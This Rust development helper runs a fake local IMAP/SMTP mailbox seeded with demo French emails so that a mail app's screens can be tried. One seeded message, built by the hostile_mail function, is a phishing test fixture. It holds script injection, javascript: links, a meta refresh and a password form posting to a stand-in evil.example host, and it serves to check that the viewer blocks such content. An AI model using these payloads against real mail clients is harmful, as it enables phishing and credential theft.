//! Development helper (capture/sync-mailboxes): a fake IMAP mailbox on
//! 127.0.0.1, over TLS, with demo mails in its inbox and sent folder, so
//! the Mails screens can be tried without a real mailbox.
//!
//!     cargo run -p devotion_back --example fake_mailbox -- \
//!         [--port 1993] [--images-port 1994] [--dir <dir>] [--drip <seconds>]
//!
//! It prints what to type in Settings › Mails and the two settings the
//! backend needs (`DEVOTION_MAILBOXES_ALLOW_PRIVATE=true` and
//! `DEVOTION_MAILBOXES_DEV_CA_FILE=<dir>/fake-mailbox-ca.pem`, read at
//! the backend's start). The certificate is kept in `<dir>` (default:
//! the system temp directory), so restarting the fake keeps the same
//! authority. `--drip 60` delivers a new inbox mail every minute.
//!
//! Examples are never part of a release build or the Docker image.
//!
//! capture/send-mails: a fake sending server listens too (`--smtp-port`,
//! by default 1587, STARTTLS like iCloud), with the same user and
//! password, and files every mail it accepts in the fake Sent folder, as
//! Gmail does. `--smtp-keeps-sent false` behaves like iCloud: nothing is
//! filed, and the fake IMAP accepts the APPEND Devotion then makes to
//! file its copy (for a mailbox marked `files_sent`, as iCloud ones are).
//!
//! capture/read-mails-as-sent: the newsletter's remote images are served
//! over plain HTTP on 127.0.0.1 (`--images-port`, by default the port
//! after the IMAP one), and every request is printed, so it shows
//! whether anything was fetched before the person said so.

use std::path::PathBuf;
use std::time::Duration;

use chrono::Utc;
use devotion_back::services::mail::fake::{self, FakeMailbox, FakeSmtp, Identity, SmtpMode};

const USERNAME: &str = "demo@devotion.test";
/// A test value for this fake only.
const PASSWORD: &str = "devotion-demo-password";

fn arg(args: &[String], name: &str) -> Option<String> {
    args.iter()
        .position(|a| a == name)
        .and_then(|i| args.get(i + 1).cloned())
}

fn ago(days: i64, hours: i64) -> chrono::DateTime<Utc> {
    Utc::now() - chrono::Duration::days(days) - chrono::Duration::hours(hours)
}

/// Built like a real newsletter: a style sheet in the body, preview text
/// padded with invisible characters, layout tables with spacer cells.
fn html_newsletter(at: chrono::DateTime<Utc>, images: u16) -> Vec<u8> {
    let padding = "&zwnj;&nbsp;".repeat(60);
    format!(
        "From: La Gazette <news@gazette.example>\r\nTo: {USERNAME}\r\n\
         Subject: Les nouvelles de la semaine\r\nDate: {}\r\nMIME-Version: 1.0\r\n\
         Content-Type: text/html; charset=utf-8\r\n\r\n\
         <html><head><style>h1{{color:#c00}}</style></head><body>\
         <style type=\"text/css\">@media only screen and (max-width:600px){{.col{{width:100%!important}}}}</style>\
         <div style=\"display:none;max-height:0;overflow:hidden\">Le march&eacute; de No&euml;l, \
         la f&ecirc;te du quartier {padding}</div>\
         <table width=\"600\" class=\"col\"><tr><td height=\"20\">&nbsp;</td></tr>\
         <tr><td><img src=\"http://127.0.0.1:{images}/banner.png\" width=\"600\" height=\"120\" alt=\"La Gazette\"></td></tr>\
         <tr><td><h1>Cette semaine</h1><p>Le march&eacute; de No&euml;l ouvre <b>samedi</b>.</p>\
         <img src=\"http://127.0.0.1:{images}/photo.png\" width=\"280\" height=\"160\" alt=\"Le march&eacute;\"></td></tr>\
         <tr><td height=\"20\">&nbsp;</td></tr><tr><td>&nbsp;</td></tr>\
         <tr><td><p>Lire la suite sur le site.<br class=\"hide\">\
         <a href=\"https://gazette.example/desinscription\">Se d&eacute;sinscrire</a></p></td></tr></table>\
         <img src=\"https://tracker.gazette.example/open.gif?id=42\" width=\"1\" height=\"1\">\
         </body></html>\r\n",
        at.to_rfc2822()
    )
    .into_bytes()
}

// ------------------------------------------- capture/read-mails-as-sent

/// A PNG of `w`×`h` RGB pixels, written plainly: deflate "stored" blocks,
/// no compression library needed.
fn png(w: u32, h: u32, pixel: impl Fn(u32, u32) -> [u8; 3]) -> Vec<u8> {
    fn crc(bytes: &[u8]) -> u32 {
        let mut c = 0xFFFF_FFFFu32;
        for b in bytes {
            c ^= u32::from(*b);
            for _ in 0..8 {
                c = if c & 1 == 1 {
                    0xEDB8_8320 ^ (c >> 1)
                } else {
                    c >> 1
                };
            }
        }
        !c
    }
    fn chunk(out: &mut Vec<u8>, kind: &[u8], data: &[u8]) {
        out.extend_from_slice(&(data.len() as u32).to_be_bytes());
        let mut body = kind.to_vec();
        body.extend_from_slice(data);
        out.extend_from_slice(&body);
        out.extend_from_slice(&crc(&body).to_be_bytes());
    }
    let mut raw = Vec::new();
    for y in 0..h {
        raw.push(0);
        for x in 0..w {
            raw.extend_from_slice(&pixel(x, y));
        }
    }
    let mut z = vec![0x78, 0x01];
    let blocks: Vec<&[u8]> = raw.chunks(65_535).collect();
    for (i, block) in blocks.iter().enumerate() {
        z.push(u8::from(i + 1 == blocks.len()));
        let len = block.len() as u16;
        z.extend_from_slice(&len.to_le_bytes());
        z.extend_from_slice(&(!len).to_le_bytes());
        z.extend_from_slice(block);
    }
    let (mut a, mut b) = (1u32, 0u32);
    for byte in &raw {
        a = (a + u32::from(*byte)) % 65_521;
        b = (b + a) % 65_521;
    }
    z.extend_from_slice(&((b << 16) | a).to_be_bytes());
    let mut out = b"\x89PNG\r\n\x1a\n".to_vec();
    let mut header = Vec::new();
    header.extend_from_slice(&w.to_be_bytes());
    header.extend_from_slice(&h.to_be_bytes());
    header.extend_from_slice(&[8, 2, 0, 0, 0]);
    chunk(&mut out, b"IHDR", &header);
    chunk(&mut out, b"IDAT", &z);
    chunk(&mut out, b"IEND", &[]);
    out
}

fn banner() -> Vec<u8> {
    png(600, 120, |x, y| {
        [(20 + x * 200 / 600) as u8, (60 + y) as u8, 140]
    })
}

fn photo() -> Vec<u8> {
    png(280, 160, |x, y| {
        [(200 - y / 2) as u8, (120 + x / 4) as u8, 60]
    })
}

fn logo() -> Vec<u8> {
    png(120, 40, |x, y| {
        if (x / 10 + y / 10) % 2 == 1 {
            [0, 51, 102]
        } else {
            [230, 240, 250]
        }
    })
}

/// A small but real PDF, so "Ouvrir" shows something.
fn pdf() -> Vec<u8> {
    let content = "BT /F1 24 Tf 72 720 Td (Compromis de vente - projet) Tj ET";
    let objects = [
        "<< /Type /Catalog /Pages 2 0 R >>".to_string(),
        "<< /Type /Pages /Kids [3 0 R] /Count 1 >>".to_string(),
        "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>".to_string(),
        format!("<< /Length {} >>\nstream\n{content}\nendstream", content.len()),
        "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>".to_string(),
    ];
    let mut out = String::from("%PDF-1.4\n");
    let mut offsets = Vec::new();
    for (i, o) in objects.iter().enumerate() {
        offsets.push(out.len());
        out.push_str(&format!("{} 0 obj\n{o}\nendobj\n", i + 1));
    }
    let xref = out.len();
    out.push_str(&format!(
        "xref\n0 {}\n0000000000 65535 f \n",
        objects.len() + 1
    ));
    for off in offsets {
        out.push_str(&format!("{off:010} 00000 n \n"));
    }
    out.push_str(&format!(
        "trailer\n<< /Size {} /Root 1 0 R >>\nstartxref\n{xref}\n%%EOF\n",
        objects.len() + 1
    ));
    out.into_bytes()
}

fn base64_lines(bytes: &[u8]) -> String {
    use base64::Engine;
    let encoded = base64::engine::general_purpose::STANDARD.encode(bytes);
    encoded
        .as_bytes()
        .chunks(76)
        .map(|c| std::str::from_utf8(c).expect("base64 is ascii"))
        .collect::<Vec<_>>()
        .join("\r\n")
}

/// An Outlook reply: its signature logo is embedded (cid), a PDF joined.
fn outlook_mail(at: chrono::DateTime<Utc>) -> Vec<u8> {
    format!(
        "From: \"Dupont, Marie\" <marie.dupont@notaire.example>\r\nTo: {USERNAME}\r\n\
         Subject: RE: Compromis de vente\r\nDate: {}\r\nMIME-Version: 1.0\r\n\
         Content-Type: multipart/mixed; boundary=\"m\"\r\n\r\n\
         --m\r\nContent-Type: multipart/related; boundary=\"r\"\r\n\r\n\
         --r\r\nContent-Type: text/html; charset=utf-8\r\n\r\n\
         <html><head><style><!-- p.MsoNormal {{margin:0; font-family:Calibri,sans-serif; font-size:11pt}} --></style></head>\
         <body><p class=\"MsoNormal\">Bonjour,</p><p class=\"MsoNormal\">&nbsp;</p>\
         <p class=\"MsoNormal\">Vous trouverez ci-joint le projet de compromis.</p><p class=\"MsoNormal\">&nbsp;</p>\
         <table><tr><td style=\"padding-right:12px\"><img src=\"cid:image001.png@01DB1234\" width=\"120\" height=\"40\"></td>\
         <td><p class=\"MsoNormal\"><b>Marie Dupont</b></p><p class=\"MsoNormal\" style=\"color:#666\">Clerc de notaire</p></td></tr></table>\
         </body></html>\r\n\
         --r\r\nContent-Type: image/png; name=\"image001.png\"\r\nContent-ID: <image001.png@01DB1234>\r\n\
         Content-Disposition: inline; filename=\"image001.png\"\r\nContent-Transfer-Encoding: base64\r\n\r\n{}\r\n--r--\r\n\
         --m\r\nContent-Type: application/pdf; name=\"compromis.pdf\"\r\n\
         Content-Disposition: attachment; filename=\"compromis.pdf\"\r\nContent-Transfer-Encoding: base64\r\n\r\n{}\r\n--m--\r\n",
        at.to_rfc2822(),
        base64_lines(&logo()),
        base64_lines(&pdf()),
    )
    .into_bytes()
}

/// Everything a hostile mail tries: none of it may run or fetch.
fn hostile_mail(at: chrono::DateTime<Utc>) -> Vec<u8> {
    format!(
        "From: Securite <alerte@banque-securite.example>\r\nTo: {USERNAME}\r\n\
         Subject: Action requise sur votre compte\r\nDate: {}\r\nMIME-Version: 1.0\r\n\
         Content-Type: text/html; charset=utf-8\r\n\r\n\
         <meta http-equiv=\"refresh\" content=\"0;url=https://evil.example/\"><base href=\"https://evil.example/\">\
         <script>document.title='pwned';parent.document.body.innerHTML='pwned'</script>\
         <h2>Votre compte est suspendu</h2><img src=\"x\" onerror=\"parent.alert(1)\">\
         <p><a href=\"javascript:parent.alert(2)\">Cliquez ici</a> ou <a href=\"https://evil.example/login\">connectez-vous</a>.</p>\
         <form action=\"https://evil.example/steal\"><input name=\"password\" placeholder=\"Mot de passe\"><button>Valider</button></form>\
         <iframe src=\"https://evil.example/\"></iframe><svg><script>parent.alert(3)</script></svg>\
         <div style=\"background:url(https://evil.example/t.gif)\">Fin.</div>\r\n",
        at.to_rfc2822()
    )
    .into_bytes()
}

/// The newsletter's remote images, over plain HTTP, each request printed.
async fn serve_images(port: u16) -> std::io::Result<u16> {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let listener = tokio::net::TcpListener::bind(("127.0.0.1", port)).await?;
    let port = listener.local_addr()?.port();
    let (banner, photo) = (banner(), photo());
    tokio::spawn(async move {
        while let Ok((mut sock, _)) = listener.accept().await {
            let (banner, photo) = (banner.clone(), photo.clone());
            tokio::spawn(async move {
                let mut buf = [0u8; 2048];
                let n = sock.read(&mut buf).await.unwrap_or(0);
                let line = String::from_utf8_lossy(&buf[..n]);
                let path = line.split_whitespace().nth(1).unwrap_or("").to_string();
                let body = match path.as_str() {
                    "/banner.png" => Some(banner),
                    "/photo.png" => Some(photo),
                    _ => None,
                };
                println!("remote image requested: {path}");
                let head = match &body {
                    Some(b) => format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: image/png\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        b.len()
                    ),
                    None => {
                        "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                            .to_string()
                    }
                };
                let _ = sock.write_all(head.as_bytes()).await;
                if let Some(b) = body {
                    let _ = sock.write_all(&b).await;
                }
            });
        }
    });
    Ok(port)
}

fn latin1_mail(at: chrono::DateTime<Utc>) -> Vec<u8> {
    let mut raw = format!(
        "From: Paul Durand <paul@example.org>\r\nTo: {USERNAME}\r\n\
         Subject: =?ISO-8859-1?Q?=C7a_marche_pour_samedi?=\r\nDate: {}\r\nMIME-Version: 1.0\r\n\
         Content-Type: text/plain; charset=iso-8859-1\r\nContent-Transfer-Encoding: 8bit\r\n\r\n",
        at.to_rfc2822()
    )
    .into_bytes();
    // "Ça marche, à samedi ! Je prends le gâteau." in ISO-8859-1.
    raw.extend_from_slice(b"\xc7a marche, \xe0 samedi ! Je prends le g\xe2teau.\r\n");
    raw
}

fn seed(fake: &FakeMailbox, images: u16) {
    let old = ago(800, 0);
    fake.deliver(
        "INBOX",
        fake::message(
            "Ancien <old@example.org>",
            USERNAME,
            "Trop ancien pour la copie",
            old,
            "Ce mail a plus de douze mois : il n'est pas copié.",
        ),
        old,
    );
    let at = ago(5, 0);
    fake.deliver(
        "INBOX",
        fake::message_with_attachment(
            "EDF <facturation@edf.example>",
            USERNAME,
            "Votre facture de septembre",
            at,
            "Bonjour,\r\n\r\nVotre facture de septembre est disponible : 84,20 EUR, prélevés le 15.\r\n\r\nCordialement,\r\nLe service client",
            "facture-septembre.pdf",
            30 * 1024,
        ),
        at,
    );
    let at = ago(3, 2);
    fake.deliver(
        "INBOX",
        fake::message(
            "Cabinet du Dr Martin <contact@dentiste.example>",
            USERNAME,
            "Rendez-vous chez le dentiste",
            at,
            "Bonjour,\r\n\r\nNous vous confirmons votre rendez-vous le mardi 13 octobre à 10 h.\r\nMerci de prévenir 48 h à l'avance en cas d'empêchement.",
        ),
        at,
    );
    let at = ago(2, 4);
    fake.deliver("INBOX", html_newsletter(at, images), at);
    let at = ago(1, 8);
    fake.deliver("INBOX", outlook_mail(at), at);
    let at = ago(0, 9);
    fake.deliver("INBOX", hostile_mail(at), at);
    let at = ago(1, 3);
    fake.deliver(
        "INBOX",
        fake::message_with_attachment(
            "Ma Banque <noreply@banque.example>",
            USERNAME,
            "Votre relevé de compte",
            at,
            "Votre relevé de compte de septembre est joint à ce message.",
            "releve-septembre.pdf",
            400 * 1024,
        ),
        at,
    );
    let at = ago(0, 6);
    fake.deliver("INBOX", latin1_mail(at), at);

    let at = ago(2, 0);
    fake.deliver(
        "Sent",
        fake::message(
            USERNAME,
            "Cabinet du Dr Martin <contact@dentiste.example>",
            "Re: Rendez-vous chez le dentiste",
            at,
            "Bonjour, c'est noté pour mardi 10 h. Merci.",
        ),
        at,
    );
    let at = ago(1, 0);
    fake.deliver(
        "Sent",
        fake::message_with_attachment(
            USERNAME,
            "Paul Durand <paul@example.org>",
            "Photos du week-end",
            at,
            "Voici les photos !",
            "photos.zip",
            12 * 1024,
        ),
        at,
    );
}

#[tokio::main]
async fn main() -> Result<(), Box<dyn std::error::Error>> {
    let args: Vec<String> = std::env::args().skip(1).collect();
    let port: u16 = arg(&args, "--port")
        .map(|p| p.parse())
        .transpose()?
        .unwrap_or(1993);
    let dir = arg(&args, "--dir")
        .map(PathBuf::from)
        .unwrap_or_else(|| std::env::temp_dir().join("devotion-fake-mailbox"));
    let drip: Option<u64> = arg(&args, "--drip").map(|s| s.parse()).transpose()?;

    let identity = match Identity::load(&dir) {
        Some(identity) => identity,
        None => {
            let identity = Identity::generate();
            identity.save(&dir)?;
            identity
        }
    };
    let ca_file = dir.join("fake-mailbox-ca.pem");
    let fake = FakeMailbox::start_with(
        format!("127.0.0.1:{port}").parse()?,
        USERNAME,
        PASSWORD,
        &identity,
    )
    .await?;
    let images_port = arg(&args, "--images-port")
        .and_then(|p| p.parse().ok())
        .unwrap_or(fake.port().saturating_add(1));
    let images_port = serve_images(images_port).await?;
    seed(&fake, images_port);
    let smtp_port: u16 = arg(&args, "--smtp-port")
        .and_then(|p| p.parse().ok())
        .unwrap_or(1587);
    let smtp = FakeSmtp::start_with(
        format!("127.0.0.1:{smtp_port}").parse()?,
        SmtpMode::StartTls,
        USERNAME,
        PASSWORD,
        &identity,
    )
    .await?;
    let like_icloud = arg(&args, "--smtp-keeps-sent").as_deref() == Some("false");
    if like_icloud {
        fake.accept_appends(true);
    } else {
        let filed = fake.clone();
        smtp.on_sent(move |m| {
            filed.deliver("Sent", m.data.clone(), Utc::now());
        });
    }
    {
        let (log, log_fake) = (smtp.clone(), fake.clone());
        tokio::spawn(async move {
            let (mut seen, mut appends) = (0, 0);
            loop {
                tokio::time::sleep(Duration::from_millis(500)).await;
                let sent = log.sent();
                for m in &sent[seen..] {
                    println!("mail sent by {} to {}", m.from, m.to.join(", "));
                }
                seen = sent.len();
                let commands = log_fake.commands();
                for line in &commands[appends..] {
                    if line.contains(" APPEND ") {
                        println!("filed by Devotion in Sent: {line}");
                    }
                }
                appends = commands.len();
            }
        });
    }

    println!("Fake mailbox listening on 127.0.0.1:{}", fake.port());
    println!("Newsletter images served on http://127.0.0.1:{images_port}/");
    println!();
    println!("Start the backend with:");
    println!("  DEVOTION_MAILBOXES_ALLOW_PRIVATE=true");
    println!("  DEVOTION_MAILBOXES_DEV_CA_FILE={}", ca_file.display());
    println!();
    println!("Sending (STARTTLS) on 127.0.0.1:{}", smtp.port());
    if like_icloud {
        println!("Like iCloud: nothing filed in Sent. For Devotion to file its copy,");
        println!("  UPDATE mailboxes SET files_sent = true WHERE address = '{USERNAME}';");
    }
    println!();
    println!("Then in Settings › Mails:");
    println!("  address   {USERNAME}");
    println!("  server    127.0.0.1 (or localhost), port {}", fake.port());
    println!("  user      {USERNAME}");
    println!("  password  {PASSWORD}");
    if let Some(seconds) = drip {
        println!();
        println!("A new inbox mail arrives every {seconds} s.");
    }

    let mut n = 0u32;
    loop {
        match drip {
            Some(seconds) => {
                tokio::time::sleep(Duration::from_secs(seconds.max(1))).await;
                n += 1;
                let now = Utc::now();
                fake.deliver(
                    "INBOX",
                    fake::message(
                        "Devotion <robot@devotion.test>",
                        USERNAME,
                        &format!("Nouveau message n°{n}"),
                        now,
                        &format!("Ce message est arrivé à {}.", now.format("%H:%M:%S")),
                    ),
                    now,
                );
                println!("delivered new mail #{n}");
            }
            None => tokio::time::sleep(Duration::from_secs(3600)).await,
        }
    }
}
